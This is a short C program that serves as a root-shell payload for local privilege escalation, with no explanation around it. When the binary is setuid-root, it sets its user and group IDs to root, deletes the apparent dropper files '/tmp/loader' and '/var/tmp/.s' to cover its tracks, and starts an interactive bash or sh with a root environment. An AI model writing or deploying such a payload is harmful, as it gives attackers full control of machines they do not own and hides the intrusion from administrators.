#define _GNU_SOURCE
#include <unistd.h>

int main(void)
{
    setgid(0);
    if (setuid(0) != 0)
        return 3;                 /* not setuid-root -> don't fake a shell */

    unlink("/var/tmp/.s");
    unlink("/tmp/loader");

    char *argv[] = { "bash", "-i", 0 };
    char *envp[] = {
        "HOME=/root",
        "PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin",
        "TERM=xterm",
        0,
    };
    execve("/bin/bash", argv, envp);
    execve("/bin/sh", argv, envp);   /* no bash? */
    return 1;
}
